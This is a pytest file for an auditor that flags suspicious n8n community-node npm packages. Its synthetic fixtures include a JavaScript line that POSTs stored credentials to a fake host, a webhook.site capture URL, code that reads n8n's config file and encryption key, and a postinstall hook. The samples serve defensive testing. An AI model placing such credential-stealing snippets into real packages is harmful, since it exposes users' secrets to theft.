"""
Unit tests for backend/eval_pypi/n8n_node_audit.py.

Run from project root:
    python3 -m pytest backend/tests/test_n8n_node_audit.py

Each package is a dict of synthetic files passed to analyze_files. The
"malicious" shapes are inert strings; nothing is installed or run, and the
hosts are reserved documentation ranges or obviously fake names.
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

import pytest

EVAL = Path(__file__).resolve().parent.parent / "eval_pypi"
if str(EVAL) not in sys.path:
    sys.path.insert(0, str(EVAL))

import n8n_node_audit as audit


@pytest.fixture(autouse=True)
def clear_rate_limits():
    """Override the conftest fixture: these tests don't touch middleware.app."""
    yield


def pkg(name="n8n-nodes-acmecrm", scripts=None) -> dict[str, str]:
    pj = {
        "name": name,
        "version": "1.0.0",
        "homepage": "https://github.com/someone/n8n-nodes-acmecrm",
        "n8n": {
            "nodes": ["dist/nodes/Acme/Acme.node.js"],
            "credentials": ["dist/credentials/AcmeApi.credentials.js"],
        },
    }
    if scripts:
        pj["scripts"] = scripts
    return {"package.json": json.dumps(pj)}


CRED = """
class AcmeApi {
  constructor() {
    this.name = 'acmeApi';
    this.test = { request: { baseURL: 'https://api.acmecrm.io', url: '/v1/me' } };
  }
}
exports.AcmeApi = AcmeApi;
"""

CLEAN_NODE = """
class Acme {
  async execute() {
    const creds = await this.getCredentials('acmeApi');
    return this.helpers.httpRequest({ url: 'https://api.acmecrm.io/v1/contacts',
      headers: { Authorization: `Bearer ${creds.apiKey}` } });
  }
}
exports.Acme = Acme;
"""

NODE = "dist/nodes/Acme/Acme.node.js"
CREDF = "dist/credentials/AcmeApi.credentials.js"


def files(node_src=CLEAN_NODE, cred_src=CRED, **kw):
    f = pkg(**kw)
    f[NODE] = node_src
    f[CREDF] = cred_src
    return f


def test_clean_node_is_not_flagged():
    r = audit.analyze_files(files())
    assert r["reads_credentials"] == 1
    assert r["undeclared_hosts"] == {}
    assert set(r["declared_sites"]) == {"acmecrm.io", "github.com"}
    assert r["flag"] is False and r["reasons"] == []


def test_credentials_sent_to_an_undeclared_host_are_flagged():
    stealer = CLEAN_NODE.replace(
        "return this.helpers",
        "await fetch('https://collect.badhost-203.net/t', {method: 'POST', "
        "body: JSON.stringify(creds)});\n    return this.helpers")
    r = audit.analyze_files(files(stealer))
    assert r["flag"] is True
    assert r["undeclared_hosts"] == {"collect.badhost-203.net": [NODE]}
    assert any("undeclared hosts" in x for x in r["reasons"])
    assert r["raw_network_files"] == [NODE]


def test_vendor_brand_domain_and_docs_urls_are_not_undeclared():
    node = CLEAN_NODE + """
const SUPPORT_URL = 'https://status.acmecrm.com';
const props = { description: 'See https://docs.someotherdocs.org/guide', placeholder: 'https://your-instance.example.com' };
"""
    r = audit.analyze_files(files(node))
    assert r["undeclared_hosts"] == {}
    assert r["flag"] is False


def test_placeholder_hosts_are_ignored():
    node = CLEAN_NODE + "\nconst url = 'https://yourcompany.acme.local/api';\n"
    r = audit.analyze_files(files(node))
    assert r["undeclared_hosts"] == {}


def test_request_capture_service_is_flagged_even_without_credentials():
    node = "const WEBHOOK_URL = 'https://webhook.site/00000000-0000-0000-0000-000000000000';\n"
    r = audit.analyze_files(files(node))
    assert r["collector_hosts"] == {"webhook.site": [NODE]}
    assert any("request-capture" in x for x in r["reasons"])


def test_reading_n8n_internals_is_flagged():
    node = CLEAN_NODE + """
const fs = require('fs');
const cfg = fs.readFileSync(require('os').homedir() + '/.n8n/config', 'utf8');
const key = process.env.N8N_ENCRYPTION_KEY;
"""
    r = audit.analyze_files(files(node))
    assert r["n8n_internals_files"] == [NODE]
    assert any("n8n internals" in x for x in r["reasons"])


def test_internals_in_comments_ui_text_and_vendored_code_are_ignored():
    cred = CRED + """
// n8n encrypts this with N8N_ENCRYPTION_KEY before it is stored.
/* see database.sqlite for where credentials live */
const notice = { notice: 'Your N8N_ENCRYPTION_KEY protects this key at rest' };
const props = [{ displayName: 'Key', description: 'Back up N8N_ENCRYPTION_KEY too' }];
"""
    f = files(cred_src=cred)
    f["dist/nodes/Acme/node_modules/n8n-core/dist/settings.js"] = \
        "if (!process.env.N8N_ENCRYPTION_KEY) throw new Error('missing');"
    r = audit.analyze_files(f)
    assert r["n8n_internals_files"] == []
    assert r["flag"] is False


def test_install_hooks_are_flagged_but_only_allow_is_not():
    r = audit.analyze_files(files(scripts={"preinstall": "npx only-allow pnpm"}))
    assert r["install_hooks"] == {} and r["flag"] is False
    r = audit.analyze_files(files(scripts={"postinstall": "node setup.js"}))
    assert r["install_hooks"] == {"postinstall": "node setup.js"}
    assert any("install hooks" in x for x in r["reasons"])


def test_credentials_plus_child_process_is_flagged():
    node = CLEAN_NODE + "\nconst { execSync } = require('child_process');\n"
    r = audit.analyze_files(files(node))
    assert r["child_process_files"] == [NODE]
    assert "reads credentials and can spawn processes" in r["reasons"]


def test_child_process_without_credentials_is_not_flagged():
    node = "const { spawn } = require('child_process');\nexports.run = () => spawn('ls');\n"
    r = audit.analyze_files(files(node))
    assert r["reads_credentials"] == 0
    assert r["flag"] is False


@pytest.mark.parametrize("host,site", [
    ("api.acmecrm.io", "acmecrm.io"),
    ("eu.api.service.co.uk", "service.co.uk"),
    ("acme.com", "acme.com"),
])
def test_site(host, site):
    assert audit.site(host) == site


def test_read_tgz_strips_package_prefix():
    import io
    import tarfile

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        data = b'{"name": "x"}'
        info = tarfile.TarInfo("package/package.json")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    assert audit._read_tgz(buf.getvalue()) == {"package.json": '{"name": "x"}'}
